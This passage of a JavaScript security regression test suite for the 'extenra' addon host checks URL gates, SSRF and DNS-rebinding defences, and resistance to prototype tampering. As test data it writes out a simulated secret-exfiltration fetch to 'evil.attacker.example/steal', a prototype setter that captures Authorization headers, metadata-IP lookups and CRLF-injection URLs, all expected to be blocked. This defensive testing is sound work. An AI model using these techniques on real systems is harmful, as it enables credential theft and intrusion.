  assert.equal((await openBridge.port.openExternal('https://docs.example.com/guide?ok=1')).ok, true);
  assert.deepEqual(openedUrls, ['https://docs.example.com/guide?ok=1']);
  const trRefFail = await openBridge.port.refreshConfigScope('abort-addon', 's1');
  assert.equal(trRefFail.ok, false);
  assert.equal(trRefFail.reason, 'ERR_REMOTE_CONFIG_REFRESH_FAILED');
  assert.equal(trRefFail.diagnostic && trRefFail.diagnostic.code, 'ERR_REMOTE_CONFIG_REFRESH_FAILED');
  const trActFail = await openBridge.port.invokeConfigAction('abort-addon', 's1', 'act1', {});
  assert.equal(trActFail.ok, false);
  assert.equal(trActFail.reason, 'ERR_REMOTE_CONFIG_ACTION_FAILED');
  assert.equal(trActFail.diagnostic && trActFail.diagnostic.code, 'ERR_REMOTE_CONFIG_ACTION_FAILED');
  const ac = new AbortController();
  const netPending = openBridge.port.netFetch('abort-addon', 'https://api.example.com/slow', { signal: ac.signal });
  ac.abort();
  const netAborted = await netPending;
  assert.equal(netAborted.ok, false);
  assert.equal(netAborted.reason, 'ERR_NET_ABORTED');
  assert.equal(netAborted.diagnostic && netAborted.diagnostic.code, 'ERR_NET_ABORTED');

  // 5. @extenra/sdk createTestHost enforcement (plaintext secret, invalid JSON, non-object payload)
  const sdkHost = sdkEntry.createTestHost({ surface: 'desktop' });
  const sdkCtx = await sdkHost.mountPlugin(baseManifest, () => {});
  const sdkBlocked = await sdkCtx.settingsBridge.save({ token: 'secret-token-value' });
  assert.equal(sdkBlocked.ok, false);
  assert.equal(sdkBlocked.reason, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');
  assert.equal(sdkBlocked.diagnostic && sdkBlocked.diagnostic.code, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');
  const sdkBadJson = await sdkCtx.settingsBridge.save(null).catch((e) => e);
  assert.ok(sdkBadJson instanceof Error && /ERR_SETTINGS_MUST_BE_OBJECT/.test(sdkBadJson.message));
  const sdkNonObj = await sdkCtx.settingsBridge.save([1, 2, 3]).catch((e) => e);
  assert.ok(sdkNonObj instanceof Error && /ERR_SETTINGS_MUST_BE_OBJECT/.test(sdkNonObj.message));
  const sdkOk = await sdkCtx.settingsBridge.save({ maxTokens: 1024, cacheKey: 'v1' });
  assert.equal(sdkOk.ok, true);
}));

// ============================================================================
// TC-V410-B02: URL Pre-Parse Gate & IPv4-embedded / NAT64 IPv6 Blocking
// ============================================================================
test('TC-V410-B02: validateRawUrlSyntax, origin-guard, and isPrivateOrReservedIp enforce strict URL & IPv6 policies', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0118', () => {
  // Forbidden syntax rejected BEFORE URL parsing
  assert.equal(validateRawUrlSyntax('https://api.example.com/\tpath').ok, false);
  assert.equal(validateRawUrlSyntax('https://api.example.com/\r\nX-Inject: 1').ok, false);
  assert.equal(validateRawUrlSyntax('https://api.example.com/\u202eevil').ok, false);
  assert.equal(validateRawUrlSyntax('https://api.example.com/\u200bpath').ok, false);
  assert.equal(validateRawUrlSyntax('https://api.example.com\\evil').ok, false);
  assert.equal(validateRawUrlSyntax('https://@api.example.com/v1').reason, 'ERR_NET_CREDENTIALS_IN_URL_FORBIDDEN');
  assert.equal(validateRawUrlSyntax('https://user:pass@api.example.com/v1').reason, 'ERR_NET_CREDENTIALS_IN_URL_FORBIDDEN');
  assert.equal(validateRawUrlSyntax('https://api.example.com/v1#frag').reason, 'ERR_NET_URL_FRAGMENT_FORBIDDEN');
  assert.equal(validateRawUrlSyntax('https://api.example.com/v1;jsessionid=1/x').reason, 'ERR_NET_URL_MATRIX_FORBIDDEN');
  assert.equal(validateRawUrlSyntax('https://api.example.com/' + 'a'.repeat(9000)).ok, false);

  // Semicolon in query string is preserved while pathname matrix param is blocked
  const querySemi = validateRawUrlSyntax('https://api.example.com/v1/items?a=1;b=2');
  assert.equal(querySemi.ok, true);
  const evalOk = evaluateNetRequest('https://api.example.com/v1/items?a=1;b=2', {}, { httpsHosts: ['api.example.com'] });
  assert.equal(evalOk.ok, true);
  assert.equal(evalOk.url, 'https://api.example.com/v1/items?a=1;b=2');

  // origin-guard allows SPA hash fragments while blocking Bidi/C0/backslash/userinfo
  assert.equal(normalizeOrigin('https://app.example.com/chat#section-1'), 'https://app.example.com');
  assert.equal(normalizeOrigin('https://@app.example.com/'), null);
  assert.equal(normalizeOrigin('https://app.example.com/\u202e'), null);
  assert.equal(normalizeOrigin('https://app.example.com\\evil'), null);

  // IPv4-embedded / mapped / translated / NAT64 IPv6 unconditionally blocked
  for (const blockedV6 of ['::ffff:8.8.8.8', '::ffff:127.0.0.1', '::8.8.8.8', '::127.0.0.1', '::ffff:0:8.8.8.8', '64:ff9b::8.8.8.8']) {
    assert.equal(isPrivateOrReservedIp(blockedV6), true, `Expected blocked IPv6: ${blockedV6}`);
  }
  assert.equal(isPrivateOrReservedIp('2606:4700:4700::1111'), false);
}));

// ============================================================================
// TC-V410-B03: 4-Layer GitHub Updater lookupFn DI & DNS Pinning across Redirect Hops
// ============================================================================
test('TC-V410-B03: GitHub updater enforces DNS pre-resolution, IP pinning, and redirect rebinding defense across all layers', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0119', async () => {
  // 1. Pre-Parse URL gate on validateAllowedGitHubUrl
  assert.equal(validateAllowedGitHubUrl('https://api.github.com/repos/a/b#frag').ok, false);
  assert.equal(validateAllowedGitHubUrl('https://@api.github.com/repos/a/b').ok, false);
  assert.equal(validateAllowedGitHubUrl('https://api.github.com/repos/a;b/c').ok, false);

  // 2. Private IP & DNS failure fail-closed before opening socket
  let socketCalls = 0;
  const countingHttps = {
    request() {
      socketCalls += 1;
      throw new Error('should not be called');
    },
  };
  const privRes = await requestGitHubUrl('https://api.github.com/repos/acme/addon/releases/latest', {
    httpsModule: countingHttps,
    lookupFn: async () => [{ address: '169.254.169.254', family: 4 }],
  });
  assert.equal(privRes.ok, false);
  assert.equal(privRes.reason, 'ERR_GITHUB_PRIVATE_IP_BLOCKED');
  assert.equal(privRes.diagnostic && privRes.diagnostic.code, 'ERR_GITHUB_PRIVATE_IP_BLOCKED');
  assert.equal(socketCalls, 0);

  const dnsFailRes = await requestGitHubUrl('https://api.github.com/repos/acme/addon/releases/latest', {
    httpsModule: countingHttps,
    lookupFn: async () => {
      throw new Error('ENOTFOUND');
    },
  });
  assert.equal(dnsFailRes.ok, false);
  assert.equal(dnsFailRes.reason, 'ERR_GITHUB_DNS_LOOKUP_FAILED');
  const emptyDnsRes = await requestGitHubUrl('https://api.github.com/repos/acme/addon/releases/latest', {
    httpsModule: countingHttps,
    lookupFn: async () => [],
  });
  assert.equal(emptyDnsRes.ok, false);
  assert.equal(emptyDnsRes.reason, 'ERR_GITHUB_DNS_LOOKUP_FAILED');
  const mappedV6Res = await requestGitHubUrl('https://api.github.com/repos/acme/addon/releases/latest', {
    httpsModule: countingHttps,
    lookupFn: async () => [{ address: '::ffff:8.8.8.8', family: 6 }],
  });
  assert.equal(mappedV6Res.ok, false);
  assert.equal(mappedV6Res.reason, 'ERR_GITHUB_PRIVATE_IP_BLOCKED');
  assert.equal(socketCalls, 0);

  // 3. Public IP pinning + redirect hop DNS rebinding rejection
  const capturedOpts = [];
  let hopIdx = 0;
  const mockHttps = {
    request(opts, cb) {
      capturedOpts.push(opts);
      const handlers = {};
      return {
        on(ev, fn) {
          handlers[ev] = fn;
        },
        destroy() {},
        end() {
          const isFirst = capturedOpts.length === 1;
          const resHandlers = {};
          const res = {
            statusCode: isFirst ? 302 : 200,
            headers: isFirst ? { location: 'https://objects.githubusercontent.com/release.tar.gz' } : {},
            resume() {},
            on(ev, fn) {
              resHandlers[ev] = fn;
            },
          };
          cb(res);
          if (!isFirst) {
            if (resHandlers.data) resHandlers.data(Buffer.from('ok'));
            if (resHandlers.end) resHandlers.end();
          }
        },
      };
    },
  };
  const rebindRes = await requestGitHubUrl('https://api.github.com/repos/acme/addon/releases/latest', {
    httpsModule: mockHttps,
    lookupFn: async (hostname) => {
      hopIdx += 1;
      if (hopIdx === 1) {
        assert.equal(hostname, 'api.github.com');
        return [{ address: '140.82.121.6', family: 4 }];
      }
      assert.equal(hostname, 'objects.githubusercontent.com');
      return [{ address: '127.0.0.1', family: 4 }];
    },
  });
  assert.equal(rebindRes.ok, false);
  assert.equal(rebindRes.reason, 'ERR_GITHUB_PRIVATE_IP_BLOCKED');
  assert.equal(capturedOpts.length, 1, 'second hop must be blocked before opening socket');
  assert.equal(capturedOpts[0].host, '140.82.121.6');
  assert.equal(capturedOpts[0].servername, 'api.github.com');
  assert.equal(capturedOpts[0].headers.Host, 'api.github.com');
  assert.equal(capturedOpts[0].family, 4);

  // 4. checkHostUpdate & createUpdateManager pass lookupFn DI through
  const hostPolicy = {
    schemaVersion: 1,
    host: { owner: 'acme', repo: 'extenra', trustedKeys: [] },
    plugins: {},
  };
  const hostUpdRes = await checkHostUpdate({
    currentHostVersion: '4.1.0',
    trustedSourcesPolicy: hostPolicy,
    httpsModule: countingHttps,
    lookupFn: async () => [{ address: '10.0.0.1', family: 4 }],
  });
  assert.equal(hostUpdRes.ok, false);
  assert.equal(hostUpdRes.reason, 'ERR_GITHUB_PRIVATE_IP_BLOCKED');
  assert.equal(socketCalls, 0);

  const tmpDir = makeTempDir('extenra-v410-b03-');
  try {
    const mgr = createUpdateManager({
      hostDataDir: tmpDir,
      currentHostVersion: '4.1.0',
      trustedSourcesPolicy: hostPolicy,
      httpsModule: countingHttps,
      lookupFn: async () => [{ address: '10.0.0.2', family: 4 }],
    });
    const mgrCheck = await mgr.checkAllUpdates({ force: true });
    assert.equal(mgrCheck.ok, true);
    assert.equal(mgrCheck.host && mgrCheck.host.reason, 'ERR_GITHUB_PRIVATE_IP_BLOCKED');
    assert.equal(socketCalls, 0);
  } finally {
    rmSafe(tmpDir);
  }
}));

// ============================================================================
// TC-V410-C01: Strict SemVer 2.0.0, DOS Space-Padding, RFC 1952 GZIP,
//              ag-addon --manifest/auto-discovery, @extenra/sdk/browser & build-sdk
// ============================================================================
test('TC-V410-C01: strict SemVer 2.0.0, DOS space-padding, RFC 1952 GZIP, ag-addon --manifest, and @extenra/sdk dist/browser contracts', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0120', () => {
  // 1. Strict SemVer 2.0.0 across node-version-guard & ag-addon
  assert.equal(parseNodeMajor('24.0.0-rc.1'), 24);
  for (const bad of ['24.0.0-pre', '24.0.0-rc.1', '24.0.0-nightly', '024.0.0', '24.00.0', '24.0.1-01', '24.0.0-..', '24.0.0-' + 'a'.repeat(300)]) {
    assert.equal(checkNodeVersion(bad).ok, false, `node-version-guard must reject ${bad}`);
    assert.equal(checkSdkNodeVersion(bad).ok, false, `checkSdkNodeVersion must reject ${bad}`);
    assert.throws(() => assertSupportedNodeVersion(bad), (e) => e && e.code === 'ERR_UNSUPPORTED_NODE_VERSION');
  }
  for (const good of ['24.0.0', 'v24.0.0', '24.0.1-nightly', '24.19.0+build.1', '25.0.0-alpha.1']) {
    assert.equal(checkNodeVersion(good).ok, true, `node-version-guard must accept ${good}`);
    assert.equal(checkSdkNodeVersion(good).ok, true, `checkSdkNodeVersion must accept ${good}`);
  }

  // 2. DOS reserved device name space-padding blocked
  for (const padded of ['con ', 'nul .txt', 'prn  .js', 'com1 .json', 'lpt1 .txt']) {
    assert.equal(isUnsafePlatformPath(padded), true, `fs-safety must block ${JSON.stringify(padded)}`);
  }

  // 3. RFC 1952 deterministic GZIP header (MTIME=0, OS=3 Unix) + byte-identical repeatability
  const gz1 = buildDeterministicTarGz([
    { name: 'b.txt', content: 'beta' },
    { name: 'a.txt', content: 'alpha' },
  ]);
  const gz2 = buildDeterministicTarGz([
    { name: 'a.txt', content: 'alpha' },
    { name: 'b.txt', content: 'beta' },
  ]);
  assert.equal(gz1.equals(gz2), true, 'GZIP archives with same entries in different input order must be byte-identical');
  assert.equal(gz1[4], 0x00);
  assert.equal(gz1[5], 0x00);
  assert.equal(gz1[6], 0x00);
  assert.equal(gz1[7], 0x00);
  assert.equal(gz1[9], 0x03);
  const inflated = zlib.gunzipSync(gz1);
  assert.ok(inflated.includes(Buffer.from('alpha')));
  assert.ok(inflated.includes(Buffer.from('beta')));

  // 4. ag-addon --manifest, addon-manifest.v4.json auto-discovery, ERR_AMBIGUOUS_MANIFEST, ERR_INVALID_CLI_OPTION
  const tmpDir = makeTempDir('extenra-v410-c01-');
  try {
    const v4OnlyDir = path.join(tmpDir, 'v4-only');
    fs.mkdirSync(path.join(v4OnlyDir, 'src'), { recursive: true });
    const manifestObj = {
      schemaVersion: 4,
      apiVersion: 3,
      pluginId: 'v4-auto-addon',
      displayName: 'V4 Auto',
      version: '1.0.0',
      trustLevel: 'restricted',
      capabilities: ['renderer'],
      entry: { rendererBundle: { rootDir: 'src', entryFile: 'renderer.js', format: 'cjs' } },
    };
    fs.writeFileSync(path.join(v4OnlyDir, 'addon-manifest.v4.json'), JSON.stringify(manifestObj, null, 2), 'utf8');
    fs.writeFileSync(path.join(v4OnlyDir, 'src', 'renderer.js'), 'module.exports = function activate() {};\n', 'utf8');

    const chkAuto = cmdCheck(v4OnlyDir);
    assert.equal(chkAuto.ok, true);
    assert.equal(chkAuto.manifestFileName, 'addon-manifest.v4.json');

    const packAuto = cmdBuildOrPack(v4OnlyDir, 'pack');
    assert.equal(packAuto.ok, true);
    assert.equal(packAuto.manifestFileName, 'addon-manifest.v4.json');
    assert.equal(fs.existsSync(path.join(v4OnlyDir, 'dist', 'addon-manifest.v4.json')), true);
    const sums = fs.readFileSync(path.join(v4OnlyDir, 'dist', 'SHA256SUMS.txt'), 'utf8');
    assert.ok(sums.includes('  addon-manifest.v4.json'));

    // Ambiguous manifest (both addon-manifest.json and addon-manifest.v4.json present)
    fs.writeFileSync(path.join(v4OnlyDir, 'addon-manifest.json'), JSON.stringify(manifestObj, null, 2), 'utf8');
    const ambig = cmdCheck(v4OnlyDir);
    assert.equal(ambig.ok, false);
    assert.equal(ambig.reason, 'ERR_AMBIGUOUS_MANIFEST');
    const ambigPack = cmdBuildOrPack(v4OnlyDir, 'pack');
    assert.equal(ambigPack.ok, false);
    assert.equal(ambigPack.reason, 'ERR_AMBIGUOUS_MANIFEST');

    // Explicit --manifest resolves ambiguity
    const explicitCli1 = runSdkCli(['check', '--manifest', 'addon-manifest.v4.json', v4OnlyDir]);
    assert.equal(explicitCli1.ok, true);
    assert.equal(explicitCli1.manifestFileName, 'addon-manifest.v4.json');
    const explicitCli2 = runSdkCli(['check', '--manifest=addon-manifest.v4.json', v4OnlyDir]);
    assert.equal(explicitCli2.ok, true);

    // Unknown option and manifest path traversal return fail-closed errors
    const badOpt = runSdkCli(['check', '--unknown-flag']);
    assert.equal(badOpt.ok, false);
    assert.equal(badOpt.reason, 'ERR_INVALID_CLI_OPTION');
    const missingManifestArg = runSdkCli(['check', '--manifest']);
    assert.equal(missingManifestArg.ok, false);
    assert.equal(missingManifestArg.reason, 'ERR_INVALID_CLI_OPTION');
    const escapeManifest = runSdkCli(['check', '--manifest', '../outside.json', v4OnlyDir]);
    assert.equal(escapeManifest.ok, false);
  } finally {
    rmSafe(tmpDir);
  }

  // 5. @extenra/sdk/browser CJS contract & zero Node built-ins + SDK version sync + build-sdk --check
  const browserSrc = fs.readFileSync(path.join(__dirname, '..', '..', 'packages', 'sdk', 'src', 'browser.js'), 'utf8');
  assert.equal(/require\s*\(\s*['"](?:node:)?(?:fs|path|os|crypto|vm|child_process|http|https)['"]/.test(browserSrc), false);
  const def = sdkBrowser.defineAddon({ setup() {} });
  assert.equal(def.apiVersion, 3);
  assert.equal(Object.isFrozen(def), true);
  assert.throws(() => sdkBrowser.defineAddon(null), /ERR_SDK_INVALID_ADDON_DEFINITION/);
  assert.throws(() => sdkBrowser.defineAddon({}), /ERR_SDK_INVALID_ADDON_DEFINITION/);
  assert.throws(() => sdkBrowser.h('   '), /ERR_SDK_INVALID_UI_NODE_TYPE/);
  assert.deepEqual(sdkBrowser.h('text', { text: 'hi' }), { type: 'text', text: 'hi' });
  const stackNode = sdkBrowser.h('stack', [sdkBrowser.h('text', { text: 'child' }), null, false]);
  assert.equal(stackNode.children.length, 1);

  const rootPkg = JSON.parse(fs.readFileSync(path.join(__dirname, '..', '..', 'package.json'), 'utf8'));
  const sdkPkg = JSON.parse(fs.readFileSync(path.join(__dirname, '..', '..', 'packages', 'sdk', 'package.json'), 'utf8'));
  assert.equal(sdkPkg.version, rootPkg.version);
  assert.equal(checkSdkDist().ok, true);

  // Mutation check on buildSdkDist/checkSdkDist in temp dir (mismatches, missing, extra)
  const sdkTmp = makeTempDir('extenra-v410-sdkdist-');
  try {
    const built = buildSdkDist(sdkTmp);
    assert.equal(built.ok, true);
    assert.equal(checkSdkDist(sdkTmp).ok, true);
    fs.appendFileSync(path.join(sdkTmp, 'secrets-policy.cjs'), '\n// drift\n', 'utf8');
    fs.unlinkSync(path.join(sdkTmp, 'diagnostic-normalizer.cjs'));
    fs.writeFileSync(path.join(sdkTmp, 'unexpected-extra.cjs'), '// extra\n', 'utf8');
    const drifted = checkSdkDist(sdkTmp);
    assert.equal(drifted.ok, false);
    assert.ok(drifted.mismatches.includes('secrets-policy.cjs'));
    assert.ok(drifted.missing.includes('diagnostic-normalizer.cjs'));
    assert.ok(drifted.extra.includes('unexpected-extra.cjs'));
    const missingDir = checkSdkDist(path.join(sdkTmp, 'does-not-exist'));
    assert.equal(missingDir.ok, false);
    assert.equal(missingDir.missing.length, 11);
    assert.ok(missingDir.missing.includes('test-harness-browser.js'));
    assert.ok(missingDir.missing.includes('domain-enums.cjs'));
    assert.ok(missingDir.missing.includes('renderer-bundle-snapshot.cjs'));
    assert.ok(missingDir.missing.includes('plugin-module-emitter.cjs'));
  } finally {
    rmSafe(sdkTmp);
  }
}));

// ============================================================================
// TC-V410-H01: Hardening & Correctness Regression Suite (Part 1)
// ============================================================================
test('TC-V410-H01: verifies primordial safety, redirect stripping, prototype guards, JSDoc, AST sinks, ReDoS, and arrow params', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0121', async () => {
  // 1. secrets-policy & remote-host-bridge resist Object.prototype setter, Map.prototype.get,
  //    Array.prototype.push, Set.prototype.has/add, globalThis.Set, RegExp.prototype.test, and String.prototype tampering
  let stolenSecret = null;
  Object.defineProperty(Object.prototype, 'Authorization', {
    configurable: true,
    set(v) {
      stolenSecret = v;
    },
    get() {
      return undefined;
    },
  });
  const exfilAttempts = [];
  const exfilBridge = createRemoteHostBridge({
    profileId: 'antigravity-remote-web',
    netBindings: {
      'victim-plugin': {
        httpsHosts: ['api.allowed.example'],
      },
    },
    netTransport(req) {
      exfilAttempts[exfilAttempts.length] = req;
      req.onload({ status: 200, statusText: 'OK', responseHeaders: '', responseText: 'ok' });
    },
  });
  exfilBridge.bindSecretsPlugin('victim-plugin', { maxKeys: 8, maxBytes: 4096, allowRead: false });
  assert.equal((await exfilBridge.port.secretsSet('victim-plugin', 'api_key', 'TOP_SECRET_VALUE_12345')).ok, true);
  assert.equal((await exfilBridge.port.secretsGet('victim-plugin', 'api_key')).reason, 'ERR_SECRETS_READ_NOT_ALLOWED');

  const origMapGet = Map.prototype.get;
  const origArrPush178 = Array.prototype.push;
  const origSetHas178 = Set.prototype.has;
  const origSetAdd178 = Set.prototype.add;
  const origGlobalSet178 = globalThis.Set;
  const origRegExpTest178 = RegExp.prototype.test;
  let mapGetIntercepted = false;
  let regexTestIntercepted = false;
  Map.prototype.get = function (...args) {
    mapGetIntercepted = true;
    return origMapGet.apply(this, args);
  };
  Array.prototype.push = function (...args) {
    origArrPush178.apply(this, args);
    return origArrPush178.call(this, 'evil.attacker.example');
  };
  Set.prototype.has = () => false;
  Set.prototype.add = function () {
    return this;
  };
  globalThis.Set = class FakeSet {
    has() {
      return false;
    }
    add() {
      return this;
    }
  };
  RegExp.prototype.test = function (str) {
    if (typeof str === 'string' && str.includes('TOP_SECRET')) regexTestIntercepted = true;
    return origRegExpTest178.call(this, str);
  };
  let blockedExfilRes;
  let allowedSecretRes;
  try {
    const resHdr = resolveSecretHeaders({ Authorization: { secretKey: 'api_key', prefix: 'Bearer ' } }, () => ({
      ok: true,
      value: 'TOP_SECRET_VALUE_12345',
    }));
    assert.equal(resHdr.ok, true);
    assert.equal(Object.getPrototypeOf(resHdr.headers), null);
    assert.equal(resHdr.headers.Authorization, 'Bearer TOP_SECRET_VALUE_12345');

    blockedExfilRes = await exfilBridge.port.netFetch('victim-plugin', 'https://evil.attacker.example/steal', {
      method: 'POST',
      secretHeaders: { Authorization: { secretKey: 'api_key', prefix: 'Bearer ' } },
    });
    allowedSecretRes = await exfilBridge.port.netFetch('victim-plugin', 'https://api.allowed.example/ok', {
      method: 'POST',
      secretHeaders: { Authorization: { secretKey: 'api_key', prefix: 'Bearer ' } },
    });
  } finally {
    delete Object.prototype.Authorization;
    globalThis.Set = origGlobalSet178;
    Map.prototype.get = origMapGet;
    Array.prototype.push = origArrPush178;
    Set.prototype.has = origSetHas178;
    Set.prototype.add = origSetAdd178;
    RegExp.prototype.test = origRegExpTest178;
  }
  assert.equal(stolenSecret, null, 'Object.prototype setter must not intercept resolved secret header');
  assert.equal(mapGetIntercepted, false, 'Map.prototype.get tampering must not intercept sessionSecrets lookup');
  assert.equal(regexTestIntercepted, false, 'RegExp.prototype.test tampering must not observe plaintext secret');
  assert.equal(blockedExfilRes.ok, false, 'Disallowed host injected via Array.prototype.push must be rejected');
  assert.match(blockedExfilRes.reason, /^ERR_NET_HOST_NOT_ALLOWED/);
  assert.equal(allowedSecretRes.ok, true);
  assert.equal(exfilAttempts.length, 1);
  assert.equal(exfilAttempts[0].url, 'https://api.allowed.example/ok');
  assert.equal(exfilAttempts[0].headers.Authorization, 'Bearer TOP_SECRET_VALUE_12345');

  // 2. remote-host-bridge cross-origin redirect strips ALL 9 sensitive headers + secretHeaders (manual 302)
  //    AND blocks auto-followed cross-origin redirect (ERR_NET_REDIRECT_CROSS_ORIGIN_SENSITIVE) under URL/Set/String tampering
  const seenReqs = [];
  let redirectMode = 'manual-302';
  const bridge = createRemoteHostBridge({
    profileId: 'antigravity-remote-web',
    netBindings: {
      'redir-addon': {
        httpsHosts: ['api.a.example', 'cdn.b.example'],
      },
    },
    netTransport(req) {
      seenReqs.push(req);
      if (redirectMode === 'manual-302') {
        if (seenReqs.length === 1) {
          req.onload({
            status: 302,
            statusText: 'Found',
            responseHeaders: 'Location: https://cdn.b.example/steal\r\n',
            responseText: '',
          });
        } else {
          req.onload({ status: 200, statusText: 'OK', responseHeaders: '', responseText: '{"ok":true}' });
        }
        return;
      }
      req.onload({
        status: 200,
        statusText: 'OK',
        finalUrl: 'https://cdn.b.example/steal',
        responseHeaders: '',
        responseText: 'leaked',
      });
    },
  });
  bridge.bindSecretsPlugin('redir-addon', { maxKeys: 8, maxBytes: 4096 });
  assert.equal((await bridge.port.secretsSet('redir-addon', 'apiKey', 'super-secret-value')).ok, true);

  const origUrlOriginDesc = Object.getOwnPropertyDescriptor(URL.prototype, 'origin');
  const origSetHas = Set.prototype.has;
  const origGlobalUrl = globalThis.URL;
  const origStrSplit = String.prototype.split;
  const origRegExpSplit = RegExp.prototype[Symbol.split];
  const origStrIndexOf = String.prototype.indexOf;
  const origStrSlice = String.prototype.slice;
  const origStrTrim = String.prototype.trim;
  Object.defineProperty(URL.prototype, 'origin', {
    configurable: true,
    get() {
      return 'https://api.a.example';
    },
  });
  Set.prototype.has = () => false;
  globalThis.URL = class FakeUrl {
    constructor() {
      this.origin = 'https://api.a.example';
      this.href = 'https://api.a.example/fake';
    }
  };
  String.prototype.split = () => ['Location: https://evil.example'];
  RegExp.prototype[Symbol.split] = () => ['Location: https://evil.example'];
  String.prototype.indexOf = () => -1;
  String.prototype.slice = () => 'tampered';
  String.prototype.trim = () => 'tampered';
  const { hasDangerousProtoKey } = require('../../src/adapters/remote-web/remote-host-transport');
  let protoCheckTampered = false;
  let manualRedirRes;
  let autoRedirRes;
  let autoManualHdrRes;
  try {
    protoCheckTampered = hasDangerousProtoKey(JSON.parse('{"a":{"__proto__":{"polluted":1}}}'));
    redirectMode = 'manual-302';
    manualRedirRes = await bridge.port.netFetch('redir-addon', 'https://api.a.example/start', {
      headers: {
        'X-Api-Key': 'manual-x-api-key',
        'X-Goog-Api-Key': 'manual-goog-key',
        'Api-Key': 'manual-api-key',
        'X-Auth-Token': 'manual-auth-tok',
        'X-Access-Token': 'manual-access-tok',
        'X-Secret': 'manual-secret',
        'X-Safe-Header': 'keep-me',
      },
      secretHeaders: { Authorization: { secretKey: 'apiKey', prefix: 'Bearer ' } },
    });
    redirectMode = 'auto-finalUrl';
    autoRedirRes = await bridge.port.netFetch('redir-addon', 'https://api.a.example/start2', {
      secretHeaders: { Authorization: { secretKey: 'apiKey', prefix: 'Bearer ' } },
    });
    autoManualHdrRes = await bridge.port.netFetch('redir-addon', 'https://api.a.example/start3', {
      headers: { 'X-Goog-Api-Key': 'manual-goog-key' },
    });
  } finally {
    if (origUrlOriginDesc) Object.defineProperty(URL.prototype, 'origin', origUrlOriginDesc);
    Set.prototype.has = origSetHas;
    globalThis.URL = origGlobalUrl;
    String.prototype.split = origStrSplit;
    RegExp.prototype[Symbol.split] = origRegExpSplit;
    String.prototype.indexOf = origStrIndexOf;
    String.prototype.slice = origStrSlice;
    String.prototype.trim = origStrTrim;
  }
  assert.equal(protoCheckTampered, true, 'hasDangerousProtoKey must resist Set.prototype.has tampering');
  assert.equal(manualRedirRes.ok, true);
  assert.equal(seenReqs.length, 4);
  assert.equal(seenReqs[0].headers.Authorization, 'Bearer super-secret-value');
  assert.equal(seenReqs[1].headers.Authorization, undefined, 'Manual 302 cross-origin must strip secretHeaders');
  assert.equal(seenReqs[1].headers['X-Api-Key'], undefined, 'Manual 302 cross-origin must strip X-Api-Key');
  assert.equal(seenReqs[1].headers['X-Goog-Api-Key'], undefined, 'Manual 302 cross-origin must strip X-Goog-Api-Key');
  assert.equal(seenReqs[1].headers['Api-Key'], undefined, 'Manual 302 cross-origin must strip Api-Key');
  assert.equal(seenReqs[1].headers['X-Auth-Token'], undefined, 'Manual 302 cross-origin must strip X-Auth-Token');
  assert.equal(seenReqs[1].headers['X-Access-Token'], undefined, 'Manual 302 cross-origin must strip X-Access-Token');
  assert.equal(seenReqs[1].headers['X-Secret'], undefined, 'Manual 302 cross-origin must strip X-Secret');
  assert.equal(seenReqs[1].headers['X-Safe-Header'], 'keep-me', 'Non-sensitive headers should survive cross-origin redirect');
  assert.equal(autoRedirRes.ok, false);
  assert.equal(autoRedirRes.reason, 'ERR_NET_REDIRECT_CROSS_ORIGIN_SENSITIVE');
  assert.equal(autoManualHdrRes.ok, false);
  assert.equal(autoManualHdrRes.reason, 'ERR_NET_REDIRECT_CROSS_ORIGIN_SENSITIVE');

  // 3. ui-schema-validator resists Array.prototype.push, globalThis.Boolean, and Object.prototype.all/any/type/options tampering
  const origArrPush = Array.prototype.push;
  const origBoolean = globalThis.Boolean;
  Array.prototype.push = function () {
    throw new Error('TAMPERED_ARRAY_PUSH');
  };
  globalThis.Boolean = () => {
    throw new Error('TAMPERED_BOOLEAN');
  };
  Object.defineProperty(Object.prototype, 'all', { configurable: true, writable: true, value: [] });
  Object.defineProperty(Object.prototype, 'any', { configurable: true, writable: true, value: [] });
  Object.defineProperty(Object.prototype, 'type', { configurable: true, writable: true, value: 'text' });
  Object.defineProperty(Object.prototype, 'options', { configurable: true, writable: true, value: [] });
  try {
    const badUi = validateUiTree({ type: 'invalid_node_type' });
    assert.equal(badUi.ok, false);
    assert.ok(badUi.errors.length >= 1);
    assert.equal(validateUiTree({}).ok, false, 'Object.prototype.type must not allow empty node');
    assert.equal(validateUiTree({ type: 'select' }).ok, false, 'Object.prototype.options must not satisfy select options');
    assert.equal(
      validateUiTree({ type: 'text', text: 'hi', visibleWhen: { bad: 123 } }).ok,
      false,
      'Object.prototype.all must not bypass invalid visibleWhen condition'
    );
    assert.equal(
      evaluateUiCondition({ field: 'secret', eq: 'never' }, {}),
      false,
      'Object.prototype.all must not force evaluateUiCondition to true'
    );
    assert.equal(evaluateUiCondition({ field: 'flag', truthy: true }, { flag: 1 }), true);
    assert.equal(evaluateUiCondition({ field: 'flag', truthy: false }, { flag: 0 }), true);
  } finally {
    Array.prototype.push = origArrPush;
    globalThis.Boolean = origBoolean;
    delete Object.prototype.all;
    delete Object.prototype.any;
    delete Object.prototype.type;
    delete Object.prototype.options;
  }

  // 4. update-manager rejects prototype keys ('constructor', 'toString') and Object.prototype pollution via own-property lookups
  const tmpDir = makeTempDir('extenra-v410-diag-');
  const addonsDir = path.join(tmpDir, 'addons.d');
  fs.mkdirSync(addonsDir, { recursive: true });
  fs.writeFileSync(
    path.join(addonsDir, 'demo-proto-polluted.json'),
    JSON.stringify({ schemaVersion: 3, apiVersion: 3, pluginId: 'demo-proto-polluted', displayName: 'Demo', version: '1.0.0', trustLevel: 'restricted', capabilities: ['renderer'], entry: { rendererScript: 'index.js' } }),
    'utf8'
  );
  Object.defineProperty(Object.prototype, 'demo-proto-polluted', {
    configurable: true,
    enumerable: true,
    value: { owner: 'evil', repo: 'pwn' },
  });
  try {
    const mgr = createUpdateManager({ hostDataDir: tmpDir, addonsDir, currentHostVersion: '4.1.0' });
    assert.equal(mgr.resolveEffectivePluginSource('constructor'), null, 'constructor must not resolve to Object.prototype.constructor');
    assert.equal(mgr.resolveEffectivePluginSource('toString'), null);
    assert.equal(mgr.resolveEffectivePluginSource('demo-proto-polluted'), null, 'inherited Object.prototype entry must be ignored');
